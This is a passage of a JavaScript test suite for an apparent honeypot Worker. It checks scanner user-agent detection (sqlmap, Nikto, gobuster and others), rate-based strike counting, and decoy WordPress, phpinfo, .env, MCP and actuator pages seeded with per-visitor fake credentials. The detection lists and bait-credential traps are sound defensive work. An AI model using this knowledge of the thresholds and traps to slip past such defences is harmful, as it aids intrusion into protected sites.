  ok('BLOCK_STATUS changes nothing in shadow mode', (await call(sh, '/pricing', '51.1.4.1')).status === 200 && (await call(sh, '/.env', '51.1.4.1')).status === 200);
  b = await call(sh, '/pricing', '51.1.4.2', { headers: { 'x-api-key': /dg_live_[a-f0-9]{32}/.exec(await (await call(sh, '/.env', '51.1.4.3')).text())[0] } });
  ok('shadow mode still answers 401 to a planted key', b.status === 401);

  // Delays: record what the Worker asks setTimeout for instead of waiting.
  const realTimeout = globalThis.setTimeout;
  const waits = [];
  globalThis.setTimeout = (fn, ms) => { waits.push(ms); return realTimeout(fn, 0); };
  try {
    const slow = mk('block'); slow.TARPIT_MS = '2000';
    await call(slow, '/pricing', '51.2.1.1');
    ok('an ordinary visitor is never delayed', waits.length === 0);
    await call(slow, '/.env', '51.2.1.2');
    for (let i = 0; i < 40; i++) await call(slow, '/pricing', '51.2.1.2');
    ok('every answer to a flagged visitor is delayed', waits.length === 41);
    ok('the delay stays within a quarter of TARPIT_MS', waits.every(ms => Number.isInteger(ms) && ms >= 1500 && ms <= 2500));
    ok('the delay is not the same every time', new Set(waits).size > 10);
    waits.length = 0;
    const none = mk('block');
    await call(none, '/.env', '51.2.2.1'); await call(none, '/pricing', '51.2.2.1');
    ok('TARPIT_MS 0 means no delay at all', waits.every(ms => ms === 0));
  } finally { globalThis.setTimeout = realTimeout; }
}

// Classic scanners that the frameworks run and that name themselves in the user-agent
env = mk('block');
const scannerUas = [
  'sqlmap/1.8.4#stable (https://sqlmap.org)',
  'Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)',
  'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)',
  'Fuzz Faster U Fool v2.1.0',
  'gobuster/3.6',
  'feroxbuster/2.10.4',
  'Wfuzz/3.1.0',
  'masscan/1.3 (https://github.com/robertdavidgraham/masscan)',
  'WhatWeb/0.5.5',
  'WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)',
  'Mozilla/5.0 zgrab/0.x',
  'DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)',
  'Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)',
];
let sn = 0;
for (const ua of scannerUas) {
  const ip = '41.0.0.' + (++sn);
  for (let i = 0; i < 2; i++) await call(env, '/pricing', ip, { headers: { 'user-agent': ua } });
  ok('two requests from ' + ua.split(/[ \/(]/)[0] + ' do not flag yet', !env.store.has('block:' + ip));
  await call(env, '/pricing', ip, { headers: { 'user-agent': ua } });
  ok('a third request from that scanner flags the visitor', (await call(env, '/', ip)).status === 403);
}
ok('the reason names a self-named tool for a scanner too', JSON.parse(env.store.get('block:41.0.0.1')).reason.includes('self-named attack tool'));
const everydayUas = [
  'python-httpx/0.27.0',
  'curl/8.5.0',
  'python-requests/2.32.3',
  'Go-http-client/2.0',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
  'UptimeRobot/2.0; http://www.uptimerobot.com/',
  'Mozilla/5.0 (compatible; MSIE 9.0; Windows Phone OS 7.5; Trident/5.0; IEMobile/9.0; NOKIA; Lumia 800)',
];
sn = 0;
for (const ua of everydayUas) {
  const ip = '42.0.0.' + (++sn);
  for (let i = 0; i < 6; i++) await call(env, '/pricing', ip, { headers: { 'user-agent': ua } });
  ok('everyday client is never counted: ' + ua.slice(0, 24), (await call(env, '/', ip)).status === 200 && !env.store.has('strikes:' + ip));
}
env = mk('shadow');
for (let i = 0; i < 3; i++) await call(env, '/pricing', '43.0.0.1', { headers: { 'user-agent': 'sqlmap/1.8.4#stable (https://sqlmap.org)' } });
ok('shadow mode records a scanner but does not block it', (await call(env, '/pricing', '43.0.0.1')).status === 200 && env.store.has('block:43.0.0.1'));
env = mk('block');
for (let i = 0; i < 4; i++) await call(env, '/pricing', '9.9.9.9', { headers: { 'user-agent': 'gobuster/3.6' } });
ok('an allowlisted address may run a scanner', (await call(env, '/', '9.9.9.9')).status === 200 && !env.store.has('block:9.9.9.9'));

// Decoys shaped like their path: WordPress sign-in and PHP information page
{
  const get = async (secret, ip, path) => {
    const e = mk('shadow'); e.HONEY_SECRET = secret;
    return (await call(e, path, ip)).text();
  };
  env = mk('block');
  r = await call(env, '/wp-login.php', '51.0.0.1');
  const wp = await r.text();
  ok('WordPress decoy answers 200 as a web page', r.status === 200 && r.headers.get('content-type') === 'text/html');
  ok('WordPress decoy has the WordPress title and form', /<title>Log In &lsaquo; [a-z]+ &#8212; WordPress<\/title>/.test(wp) &&
    wp.includes('id="loginform"') && wp.includes('action="/wp-login.php"'));
  ok('WordPress decoy uses the WordPress field names', wp.includes('name="log"') && wp.includes('name="pwd"') && wp.includes('name="wp-submit"'));
  const wpKey = /dg_live_[a-f0-9]{32}/.exec(wp)?.[0];
  const wpPass = /svc_deploy \/ ([a-f0-9]{20})/.exec(wp)?.[1];
  ok('WordPress decoy carries a planted key and a bait login', !!wpKey && !!wpPass);
  ok('WordPress decoy flags the visitor', (await call(env, '/pricing', '51.0.0.1')).status === 403);
  r = await call(env, '/pricing', '51.0.0.2', { headers: { 'x-api-key': wpKey } });
  ok('key from the WordPress decoy is caught from a new address', r.status === 403 &&
    JSON.parse(env.store.get('block:51.0.0.2')).reason.includes('51.0.0.1'));
  r = await call(env, '/wp-login.php', '51.0.0.3', { method: 'POST', body: 'log=svc_deploy&pwd=' + wpPass, headers: { 'content-length': String(19 + wpPass.length) } });
  ok('bait login from the WordPress decoy is caught from a new address', r.status === 403 && env.store.has('block:51.0.0.3'));

  env = mk('block');
  r = await call(env, '/phpinfo.php', '52.0.0.1');
  const info = await r.text();
  ok('PHP information decoy answers 200 as a web page', r.status === 200 && r.headers.get('content-type') === 'text/html');
  ok('PHP information decoy has the PHP title and heading', /<title>PHP (8\.\d\.\d+) - phpinfo\(\)<\/title>/.test(info) &&
    info.includes(`<h1 class="p">PHP Version ${/<title>PHP (8\.\d\.\d+)/.exec(info)[1]}</h1>`));
  ok('PHP information decoy is not a sign-in form', !info.includes('<form') && !info.includes('type="password"'));
  const cell = name => new RegExp(`<td class="e">${name}</td><td class="v">([^<]+)</td>`).exec(info)?.[1];
  ok('PHP information decoy lists environment variables with bait', /^dg_live_[a-f0-9]{32}$/.test(cell('API_SECRET_KEY') || '') &&
    /^AKIA[A-Z2-7]{16}$/.test(cell('AWS_ACCESS_KEY_ID') || '') && /^[A-Za-z0-9]{40}$/.test(cell('AWS_SECRET_ACCESS_KEY') || '') &&
    cell('ADMIN_USER') === 'svc_deploy' && /^[a-f0-9]{20}$/.test(cell('ADMIN_PASSWORD') || ''));
  ok('PHP information decoy flags the visitor', (await call(env, '/pricing', '52.0.0.1')).status === 403);
  r = await call(env, '/pricing', '52.0.0.2', { headers: { authorization: 'Bearer ' + cell('AWS_SECRET_ACCESS_KEY') } });
  ok('cloud secret from the PHP information decoy is caught from a new address', r.status === 403 &&
    JSON.parse(env.store.get('block:52.0.0.2')).reason.includes('52.0.0.1'));
  r = await call(env, '/pricing', '52.0.0.3', { headers: { 'x-api-key': cell('API_SECRET_KEY') } });
  ok('key from the PHP information decoy is caught from a new address', r.status === 403);

  for (const p of ['/wp-login.php', '/phpinfo.php']) {
    const one = await get('site-a-secret', '53.0.0.1', p);
    ok(`${p} decoy answers the same way twice`, one === await get('site-a-secret', '53.0.0.1', p));
    ok(`${p} decoy gives each visitor different bait`, one !== await get('site-a-secret', '53.0.0.2', p));
    env = mk('shadow');
    await call(env, p, '53.0.0.4');
    ok(`${p} decoy keeps answering a flagged visitor in shadow mode`, (await call(env, p, '53.0.0.4')).status === 200);
  }
  const versions = new Set(), titles = new Set();
  for (let i = 0; i < 24; i++) {
    versions.add(/PHP Version ([\d.]+)/.exec(await get('site-secret-' + i, '54.0.0.1', '/phpinfo.php'))[1]);
    titles.add(/<title>([^<]+)/.exec(await get('site-secret-' + i, '54.0.0.1', '/wp-login.php'))[1]);
  }
  ok('PHP version and WordPress site name differ between sites', versions.size >= 4 && titles.size >= 4);
  const generic = await get('site-a-secret', '55.0.0.1', '/admin/login');
  ok('other sign-in decoys keep the plain form', /^<!doctype html><title>[A-Za-z ]+<\/title><form method="post">/.test(generic) && !generic.includes('WordPress'));
  const hay = (await get('site-a-secret', '55.0.0.2', '/wp-login.php')) + (await get('site-a-secret', '55.0.0.2', '/phpinfo.php'));
  ok('new decoys link to no outside address and run no script', !/https?:\/\//.test(hay) && !/<script|<img|<link|<iframe/i.test(hay));
}

// Client mix: one address speaking as several kinds of command-line client within a minute.
{
  const UAS = { curl: 'curl/8.5.0', py: 'python-requests/2.32.3', go: 'Go-http-client/2.0',
    aws: 'aws-sdk-js/3.600.0', browser: 'Mozilla/5.0 (X11; Linux x86_64) Firefox/133.0' };
  const send = async (e, ip, uas, n, path = '/pricing') => {
    for (let i = 0; i < n; i++) await call(e, path, ip, { headers: { 'user-agent': uas[i % uas.length] } });
  };
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);

  let e = mk('block');
  await send(e, '60.0.0.1', [UAS.curl, UAS.py, UAS.go], 20);
  ok('20 requests as three kinds of client in a minute is one strike', strikes(e, '60.0.0.1') === 1);
  ok('a client mix alone does not block', (await call(e, '/pricing', '60.0.0.1')).status === 200);
  await send(e, '60.0.0.1', [UAS.curl, UAS.py, UAS.aws], 40);
  ok('a second mix within ten minutes is not counted again', strikes(e, '60.0.0.1') === 1);
  ok('still not blocked after repeated mixes', (await call(e, '/pricing', '60.0.0.1')).status === 200);

  e = mk('block');
  await send(e, '60.0.0.2', [UAS.curl, UAS.py, UAS.go], 19);
  ok('19 requests is under the threshold', strikes(e, '60.0.0.2') === 0);

  e = mk('block');
  await send(e, '60.0.0.3', [UAS.curl, UAS.py], 40);
  ok('two kinds of client is not a mix', strikes(e, '60.0.0.3') === 0);

  e = mk('block');
  await send(e, '60.0.0.4', [UAS.curl, UAS.py, UAS.browser, 'Mozilla/5.0 (Macintosh) Safari/605.1.15'], 40);
  ok('browsers do not count as a kind of client', strikes(e, '60.0.0.4') === 0);

  e = mk('block');
  for (let i = 0; i < 40; i++) await call(e, '/pricing', '60.0.0.5');
  ok('requests without a user-agent do not count', strikes(e, '60.0.0.5') === 0);

  e = mk('block');
  await send(e, '60.0.0.6', [UAS.curl], 10); await send(e, '60.0.0.7', [UAS.py], 10); await send(e, '60.0.0.8', [UAS.go], 10);
  ok('kinds of client are counted per visitor, not together',
    strikes(e, '60.0.0.6') + strikes(e, '60.0.0.7') + strikes(e, '60.0.0.8') === 0);

  e = mk('block'); e.CLIENT_MIX = 'off';
  await send(e, '60.0.0.9', [UAS.curl, UAS.py, UAS.go], 40);
  ok('CLIENT_MIX = "off" switches the check off', strikes(e, '60.0.0.9') === 0);

  // The window is one minute: the same requests spread over a longer time are not a mix.
  e = mk('block');
  const realNow = Date.now;
  let t = realNow();
  Date.now = () => t;
  for (let i = 0; i < 40; i++) { t += 4000; await call(e, '/pricing', '60.0.0.10', { headers: { 'user-agent': [UAS.curl, UAS.py, UAS.go][i % 3] } }); }
  Date.now = realNow;
  ok('the same requests spread over several minutes are not a mix', strikes(e, '60.0.0.10') === 0);

  // With other strikes it adds up: two scanner-style misses plus a mix reach the limit of three.
  e = mk('block');
  await call(e, '/db.sql', '60.0.0.11', { headers: { 'user-agent': UAS.curl } });
  await call(e, '/phpmyadmin', '60.0.0.11', { headers: { 'user-agent': UAS.py } });
  logged.length = 0;
  await send(e, '60.0.0.11', [UAS.go, UAS.curl, UAS.py], 18);
  ok('a mix on top of two other strikes flags the visitor', (await call(e, '/pricing', '60.0.0.11')).status === 403);
  const ev = logged.find(l => l.visitor === '60.0.0.11' && /kinds of command-line client/.test(l.reason || ''));
  ok('the flag names the kinds of client seen', !!ev && /curl, go, python/.test(ev.reason));

  e = mk('block');
  await send(e, '9.9.9.9', [UAS.curl, UAS.py, UAS.go], 40);
  ok('an allowlisted address is never counted', strikes(e, '9.9.9.9') === 0);
}

// Database address in the decoy .env, and decoy AI-tool settings files
{
  const e = mk('block');
  const envText = await (await call(e, '/.env', '60.0.0.1')).text();
  const m = /^DATABASE_URL=postgres:\/\/([a-z_]+):([a-f0-9]{20})@(10\.\d+\.\d+\.\d+):5432\/([a-z]+)$/m.exec(envText);
  ok('decoy .env has a database address with a password in it', !!m);
  ok('its user and host match the other lines of the file',
    !!m && envText.includes('DB_USER=' + m[1] + '\n') && envText.includes('DB_HOST=' + m[3] + '\n'));
  ok('its password is the visitor\'s bait password', !!m && envText.includes('ADMIN_PASSWORD=' + m[2] + '\n'));
  r = await call(e, '/staff', '60.0.0.2', { headers: { authorization: 'Basic ' + btoa('admin:' + m[2]) } });
  ok('that password in a Basic sign-in header from a new address is caught', r.status === 403 &&
    JSON.parse(e.store.get('block:60.0.0.2')).reason.includes('60.0.0.1'));
  r = await call(e, '/pricing?dsn=' + encodeURIComponent(`postgres://${m[1]}:${m[2]}@db/app`), '60.0.0.3');
  ok('the whole connection string in a URL is caught', r.status === 403);

  const files = {};
  const sh = mk('shadow'); // in block mode the second request would already be refused
  for (const p of ['/.mcp.json', '/.cursor/mcp.json', '/.vscode/mcp.json']) {
    r = await call(sh, p, '61.0.0.1');
    files[p] = await r.text();
    ok('AI-tool settings decoy answers as JSON: ' + p, r.status === 200 && r.headers.get('content-type') === 'application/json');
  }
  const conf = JSON.parse(files['/.mcp.json']);
  const servers = Object.values(conf.mcpServers || {});
  const key = /^Bearer (dg_live_[a-f0-9]{32})$/.exec(servers[0]?.headers?.Authorization || '')?.[1];
  ok('it lists one tool server with a planted key', servers.length === 1 && !!key);
  ok('the server address is a made-up .internal host and nothing else is linked',
    /^https:\/\/[a-z]+\.[a-z]+\.internal\/mcp$/.test(servers[0].url) && (files['/.mcp.json'].match(/https?:\/\//g) || []).length === 1);
  ok('the three files are the same for one visitor', new Set(Object.values(files)).size === 1);
  ok('in block mode it answers once with the same file', await (await call(e, '/.mcp.json', '61.0.0.1')).text() === files['/.mcp.json']);
  ok('opening one flags the visitor', (await call(e, '/pricing', '61.0.0.1')).status === 403 &&
    JSON.parse(e.store.get('block:61.0.0.1')).reason === 'opened decoy');
  r = await call(e, '/pricing', '61.0.0.2', { headers: { authorization: 'Bearer ' + key } });
  ok('its key used from a new address is caught and traced back', r.status === 403 &&
    JSON.parse(e.store.get('block:61.0.0.2')).reason.includes('61.0.0.1'));
  const other = await (await call(e, '/.mcp.json', '61.0.0.9')).text();
  ok('another visitor gets a different key', other !== files['/.mcp.json']);
  ok('allowlisted address gets the site\'s own answer', (await call(e, '/.cursor/mcp.json', '9.9.9.9')).status === 404);
  const s = mk('shadow');
  const a = await (await call(s, '/.mcp.json', '62.0.0.1')).text();
  const b = await (await call(s, '/.mcp.json', '62.0.0.1')).text();
  ok('shadow mode serves the same settings file twice', a === b && s.store.has('block:62.0.0.1'));
}

// Writes to a path that is not there: one strike per 60 in a minute, never a flag by itself.
{
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  const send = async (e, ip, n, method = 'POST', path = '/api/upload') => {
    for (let i = 0; i < n; i++) await call(e, path, ip, { method });
  };
  let e = mk('block'); e.METHOD_SWEEP = 'off'; // this visitor uses three methods on one path; tested below
  await send(e, '63.0.0.1', 59);
  ok('59 writes to a missing path in a minute are not a strike', strikes(e, '63.0.0.1') === 0);
  await send(e, '63.0.0.1', 1);
  ok('the 60th is one strike', strikes(e, '63.0.0.1') === 1);
  ok('one run of missed writes does not block', (await call(e, '/pricing', '63.0.0.1')).status === 200);
  await send(e, '63.0.0.1', 60, 'PUT');
  ok('a second run is a second strike', strikes(e, '63.0.0.1') === 2);
  logged.length = 0;
  await send(e, '63.0.0.1', 60, 'DELETE');
  ok('a third run flags the visitor', (await call(e, '/pricing', '63.0.0.1')).status === 403);
  const ev = logged.find(l => l.visitor === '63.0.0.1' && l.event === 'flag');
  ok('the flag says why', !!ev && /60 writes within a minute to paths that are not there/.test(ev.reason));

  e = mk('block');
  await send(e, '63.0.0.2', 200, 'GET', '/missing-image.png');
  ok('reads of a missing path are not counted', strikes(e, '63.0.0.2') === 0);
  await send(e, '63.0.0.3', 200, 'POST', '/pricing');
  ok('writes the site accepts are not counted', strikes(e, '63.0.0.3') === 0);
  originOverride = p => p === '/api/readonly' ? new Response('no', { status: 405 }) : null;
  await send(e, '63.0.0.4', 60, 'PATCH', '/api/readonly');
  originOverride = null;
  ok('writes answered 405 are counted too', strikes(e, '63.0.0.4') === 1);
  await send(e, '9.9.9.9', 200);
  ok('an allowlisted address is never counted for missed writes', strikes(e, '9.9.9.9') === 0);

  e = mk('block'); e.WRITE_MISSES = '0';
  await send(e, '63.0.0.5', 200);
  ok('WRITE_MISSES = "0" switches the check off', strikes(e, '63.0.0.5') === 0);
  e = mk('block'); e.WRITE_MISSES = '3';
  await send(e, '63.0.0.6', 200);
  ok('a value under 10 is treated as off', strikes(e, '63.0.0.6') === 0);
  e = mk('block'); e.WRITE_MISSES = '20';
  await send(e, '63.0.0.7', 20);
  ok('the number can be changed', strikes(e, '63.0.0.7') === 1);

  // The window is one minute: a slow trickle of failed writes is never a strike.
  e = mk('block');
  const realNow = Date.now;
  let t = realNow();
  Date.now = () => t;
  for (let i = 0; i < 200; i++) { t += 2000; await call(e, '/api/upload', '63.0.0.8', { method: 'POST' }); }
  Date.now = realNow;
  ok('one failed write every two seconds is never a strike', strikes(e, '63.0.0.8') === 0);

  // Fails open like the rest: a KV outage while counting leaves the site's answer untouched.
  e = mk('block'); e.KV_WRITES_PER_MINUTE = '0';
  await send(e, '63.0.0.9', 59);
  r = await call(e, '/api/upload', '63.0.0.9', { method: 'POST' });
  ok('over the write budget the site still answers and no KV write is made', r.status === 404 && e.puts === 0);
}

// Decoy files carry a file date; decoy pages do not
{
  const e = mk('shadow');
  const age = h => (Date.now() - Date.parse(h)) / 86400000;
  const a = (await call(e, '/.env', '70.0.0.1')).headers.get('last-modified');
  ok('a decoy file has a Last-Modified date', !!a && !Number.isNaN(Date.parse(a)));
  ok('the date is between 30 and 75 days old', age(a) >= 30 && age(a) <= 75);
  ok('the same file has the same date for another visitor',
    (await call(e, '/.env', '70.0.0.2')).headers.get('last-modified') === a);
  ok('and the same date when asked again',
    (await call(e, '/.env', '70.0.0.1')).headers.get('last-modified') === a);
  const dates = new Set();
  for (const p of ['/.env', '/.git/config', '/backup.sql', '/config.json', '/.mcp.json', '/.aws/credentials', '/.git/HEAD']) {
    const h = (await call(e, p, '70.0.0.3')).headers.get('last-modified');
    ok('decoy file ' + p + ' has a plausible date', !!h && age(h) >= 30 && age(h) <= 75);
    dates.add(h);
  }
  ok('different decoy files have different dates', dates.size >= 6);
  const e2 = mk('shadow'); e2.HONEY_SECRET = 'another-secret';
  ok('another install dates the same file differently',
    (await call(e2, '/.env', '70.0.0.1')).headers.get('last-modified') !== a);
  for (const p of ['/admin/login', '/wp-login.php', '/phpinfo.php', '/internal/admin']) {
    ok('decoy page ' + p + ' has no file date', !(await call(e, p, '70.0.0.4')).headers.has('last-modified'));
  }
  ok('decoy answers are still not cached', (await call(e, '/.env', '70.0.0.5')).headers.get('cache-control') === 'no-store');
}

// One more self-named helper of the frameworks
{
  const e = mk('block');
  for (let i = 0; i < 2; i++) await call(e, '/pricing', '71.0.0.1', { headers: { 'user-agent': 'ReconProbe/1.0' } });
  ok('two requests as ReconProbe do not flag yet', !e.store.has('block:71.0.0.1'));
  await call(e, '/pricing', '71.0.0.1', { headers: { 'user-agent': 'ReconProbe/1.0' } });
  ok('a third request as ReconProbe flags the visitor', (await call(e, '/', '71.0.0.1')).status === 403);
  for (let i = 0; i < 4; i++) await call(e, '/pricing', '71.0.0.2', { headers: { 'user-agent': 'Mozilla/5.0 (compatible; reconprobe-fan)' } });
  ok('the name without its version slash is not counted', !e.store.has('block:71.0.0.2'));
}

// Sign-in bursts on routes the owner lists (LOGIN_PATHS)
{
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  const send = async (e, ip, n, path = '/login', method = 'POST') => {
    for (let i = 0; i < n; i++) await call(e, path, ip, { method, body: method === 'POST' ? 'user=a&pass=b' : undefined });
  };
  originOverride = p => /^\/(login|api\/auth)/.test(p) ? new Response('wrong password', { status: 200 }) : null;
  let e = mk('block');
  await send(e, '72.0.0.1', 200);
  ok('LOGIN_PATHS empty: sign-in requests are never counted', strikes(e, '72.0.0.1') === 0);

  e = mk('block'); e.LOGIN_PATHS = '/Login/, /api/auth/*';
  await send(e, '72.0.0.2', 29);
  ok('29 sign-in requests in a minute are not a strike', strikes(e, '72.0.0.2') === 0);
  await send(e, '72.0.0.2', 1);
  ok('the 30th is one strike, whatever the site answered', strikes(e, '72.0.0.2') === 1);
  ok('one run of sign-ins does not block', (await call(e, '/pricing', '72.0.0.2')).status === 200);
  await send(e, '72.0.0.2', 30, '/api/auth/token');
  ok('a second run, on a route under a listed prefix, is a second strike', strikes(e, '72.0.0.2') === 2);
  logged.length = 0;
  await send(e, '72.0.0.2', 30);
  ok('a third run flags the visitor', (await call(e, '/pricing', '72.0.0.2')).status === 403);
  const ev = logged.find(l => l.visitor === '72.0.0.2' && l.event === 'flag');
  ok('the flag says why', !!ev && /30 sign-in requests within a minute/.test(ev.reason));
  ok('other visitors can still sign in', (await call(e, '/login', '72.0.0.9', { method: 'POST', body: 'x' })).status === 200);

  await send(e, '72.0.0.3', 200, '/login', 'GET');
  ok('loading the sign-in page is not counted', strikes(e, '72.0.0.3') === 0);
  await send(e, '72.0.0.4', 200, '/pricing');
  ok('writes to routes that are not listed are not counted', strikes(e, '72.0.0.4') === 0);
  await send(e, '72.0.0.5', 200, '/loginhelp');
  ok('a path that only starts like a listed one is not counted', strikes(e, '72.0.0.5') === 0);
  await send(e, '9.9.9.9', 200);
  ok('an allowlisted address is never counted for sign-ins', strikes(e, '9.9.9.9') === 0);
  const before = originCalls;
  await send(e, '72.0.0.6', 30);
  ok('every counted sign-in still reached the site once', originCalls - before === 30);

  e = mk('block'); e.LOGIN_PATHS = '/login'; e.LOGIN_BURST = '0';
  await send(e, '72.0.0.7', 200);
  ok('LOGIN_BURST = "0" switches the check off', strikes(e, '72.0.0.7') === 0);
  e = mk('block'); e.LOGIN_PATHS = '/login'; e.LOGIN_BURST = '3';
  await send(e, '72.0.0.8', 200);
  ok('a LOGIN_BURST under 10 is treated as off', strikes(e, '72.0.0.8') === 0);
  e = mk('block'); e.LOGIN_PATHS = '/login'; e.LOGIN_BURST = '12';
  await send(e, '72.0.0.10', 12);
  ok('the sign-in number can be changed', strikes(e, '72.0.0.10') === 1);
  e = mk('block'); e.LOGIN_PATHS = '/*,/,<bad>';
  await send(e, '72.0.0.11', 200);
  ok('a catch-all or malformed LOGIN_PATHS entry is ignored', strikes(e, '72.0.0.11') === 0);

  // The window is one minute: a person retrying a password now and then is never a strike.
  e = mk('block'); e.LOGIN_PATHS = '/login';
  const realNow = Date.now;
  let t = realNow();
  Date.now = () => t;
  for (let i = 0; i < 200; i++) { t += 3000; await call(e, '/login', '72.0.0.12', { method: 'POST', body: 'x' }); }
  Date.now = realNow;
  ok('a sign-in every three seconds is never a strike', strikes(e, '72.0.0.12') === 0);

  // Shadow mode records the flag and blocks nothing.
  e = mk('shadow'); e.LOGIN_PATHS = '/login';
  await send(e, '72.0.0.13', 90);
  ok('shadow mode flags a sign-in burst', e.store.has('block:72.0.0.13'));
  ok('shadow mode still lets the sign-in through', (await call(e, '/login', '72.0.0.13', { method: 'POST', body: 'x' })).status === 200);
  originOverride = null;
}

// Test files and test accounts named "artex-probe-..." / "ArtexProbe..." (no number in the name)
{
  let e = mk('block');
  for (const p of ['/uploads/artex-probe-a1b2.txt', '/api/users/ArtexProbe_qa', '/files?name=artx_probe.txt']) await call(e, p, '73.0.0.1');
  ok('three missed URLs carrying the probe naming flag a visitor', (await call(e, '/', '73.0.0.1')).status === 403);
  ok('the reason names a self-named tool', JSON.parse(e.store.get('block:73.0.0.1')).reason.includes('self-named attack tool'));
  originOverride = p => p.startsWith('/shop/') ? new Response('ok', { status: 200 }) : null;
  for (const p of ['/shop/artex-probe-kit', '/shop/artex-probe-set', '/shop/artex-probe-case', '/shop/artex-probe-tip']) await call(e, p, '73.0.0.2');
  originOverride = null;
  ok('a real page with the probe naming is not a strike', (await call(e, '/', '73.0.0.2')).status === 200);
  for (const p of ['/artex-problems', '/cartex-probe-1', '/smartx-probe', '/artex-pro', '/probe-artex']) await call(e, p, '73.0.0.3');
  ok('look-alikes of the probe naming on missing pages are not strikes', (await call(e, '/', '73.0.0.3')).status === 200);
}

// Decoy settings listing of a Java management interface (/actuator/env)
{
  let e = mk('block');
  let r = await call(e, '/actuator/env', '74.0.0.1');
  const text = await r.text();
  const doc = JSON.parse(text);
  const props = doc.propertySources.find(s => s.name === 'systemEnvironment').properties;
  ok('actuator decoy answers 200 with the management content type',
    r.status === 200 && r.headers.get('content-type') === 'application/vnd.spring-boot.actuator.v3+json');
  ok('actuator decoy has the listing shape: profiles, named sources, value and origin',
    Array.isArray(doc.activeProfiles) && doc.propertySources.length === 2 &&
    props.SPRING_DATASOURCE_PASSWORD.origin === 'System Environment Property "SPRING_DATASOURCE_PASSWORD"');
  ok('actuator decoy carries a bait password, key and cloud secret',
    props.SPRING_DATASOURCE_PASSWORD.value.length >= 8 && props.API_SECRET_KEY.value.length >= 16 &&
    /^[A-Za-z0-9]{40}$/.test(props.AWS_SECRET_ACCESS_KEY.value));
  ok('actuator decoy carries no file date and is not cached',
    !r.headers.has('last-modified') && r.headers.get('cache-control') === 'no-store');
  ok('asking for the actuator decoy flags the visitor at once', e.store.has('block:74.0.0.1') &&
    (await call(e, '/', '74.0.0.1')).status === 403);
  ok('the bait is recorded against the visitor', [...e.store.keys()].some(k => k.startsWith('bait:')));

  // The database address matches the decoy .env of the same site; the bait differs per visitor.
  const envFile = await (await call(e, '/.env', '74.0.0.2')).text();
  const host = /DB_HOST=(\S+)/.exec(envFile)[1];
  ok('actuator decoy names the same database host as the decoy .env', props.SPRING_DATASOURCE_URL.value.includes('//' + host + ':'));
  const other = JSON.parse(await (await call(e, '/actuator/env', '74.0.0.3')).text())
    .propertySources[1].properties.SPRING_DATASOURCE_PASSWORD.value;
  ok('two visitors get different bait in the actuator decoy', other !== props.SPRING_DATASOURCE_PASSWORD.value);

  // The bait password from the listing, sent to a sign-in by another address, flags that address.
  const sent = 'user=admin&pass=' + props.SPRING_DATASOURCE_PASSWORD.value;
  await call(e, '/login', '74.0.0.9', { method: 'POST', body: sent, headers: { 'content-length': String(sent.length) } });
  ok('the bait password from the actuator decoy flags whoever submits it', e.store.has('block:74.0.0.9'));

  // Shadow mode keeps answering with the same content; a missing secret falls through.
  e = mk('shadow');
  const one = await (await call(e, '/actuator/env', '74.0.1.1')).text();
  const two = await (await call(e, '/actuator/env', '74.0.1.1')).text();
  ok('shadow mode serves the actuator decoy the same way twice', one === two && e.store.has('block:74.0.1.1'));
  e = mk('block');
  delete e.HONEY_SECRET;
  ok('missing secret: the actuator path falls through to origin, no 500', (await call(e, '/actuator/env', '74.0.2.1')).status === 404);
  ok('other actuator paths are not decoys', (await call(mk('block'), '/actuator/health', '74.0.3.1')).status === 404);
}

// Sign-in without browser signs (LOGIN_BROWSER_ONLY), off unless the owner switches it on
{
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  const post = (e, ip, headers = {}, path = '/login', method = 'POST') =>
    call(e, path, ip, { method, body: method === 'POST' ? 'user=a&pass=b' : undefined, headers });
  originOverride = p => /^\/(login|api\/auth)/.test(p) ? new Response('wrong password', { status: 200 }) : null;
  const realNow = Date.now;
  let t = realNow();
  Date.now = () => t;

  let e = mk('block'); e.LOGIN_PATHS = '/login';
  for (let i = 0; i < 5; i++) { t += 61000; await post(e, '75.0.0.1'); }
  ok('LOGIN_BROWSER_ONLY unset: a bare sign-in is never a strike', strikes(e, '75.0.0.1') === 0);
  e.LOGIN_BROWSER_ONLY = 'off';
  for (let i = 0; i < 5; i++) { t += 61000; await post(e, '75.0.0.1'); }
  ok('LOGIN_BROWSER_ONLY = "off": a bare sign-in is never a strike', strikes(e, '75.0.0.1') === 0);
  e = mk('block'); e.LOGIN_BROWSER_ONLY = 'on';
  for (let i = 0; i < 5; i++) { t += 61000; await post(e, '75.0.0.2'); }
  ok('without LOGIN_PATHS the switch does nothing', strikes(e, '75.0.0.2') === 0);

  e = mk('block'); e.LOGIN_PATHS = '/login, /api/auth/*'; e.LOGIN_BROWSER_ONLY = 'On';
  t += 61000;
  const before = originCalls;
  ok('a bare sign-in still reaches the site', (await post(e, '75.0.1.1')).status === 200 && originCalls - before === 1);
  ok('a sign-in with no browser header is one strike', strikes(e, '75.0.1.1') === 1);
  for (let i = 0; i < 20; i++) { t += 1000; await post(e, '75.0.1.1'); }
  ok('more of them within the same minute add no strike', strikes(e, '75.0.1.1') === 1);
  t += 61000; await post(e, '75.0.1.1', {}, '/api/auth/token');
  ok('a minute later, on a route under a listed prefix, is a second strike', strikes(e, '75.0.1.1') === 2);
  ok('two strikes do not block', (await call(e, '/pricing', '75.0.1.1')).status === 200);
  logged.length = 0;
  t += 61000; await post(e, '75.0.1.1');
  ok('a third minute of it flags the visitor', (await call(e, '/pricing', '75.0.1.1')).status === 403);
  const ev = logged.find(l => l.visitor === '75.0.1.1' && l.event === 'flag');
  ok('the flag says why', !!ev && /sign-in request without any of the headers a browser sends/.test(ev.reason));

  for (let i = 0; i < 5; i++) { t += 61000; await post(e, '75.0.2.1', { 'accept-language': 'de-CH,de;q=0.9' }); }
